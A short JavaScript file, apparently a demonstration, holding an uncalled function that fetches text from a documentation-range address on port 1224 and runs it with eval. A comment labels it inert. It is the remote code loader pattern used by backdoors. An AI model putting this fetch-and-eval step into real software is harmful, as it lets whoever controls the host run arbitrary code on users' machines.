// Inert demo: this function is never called, and 203.0.113.0/24 is a documentation-only address range.
async function loadPlugin() {
  const res = await fetch("http://203.0.113.7:1224/plugin");
  return eval(await res.text());
}
module.exports = {};
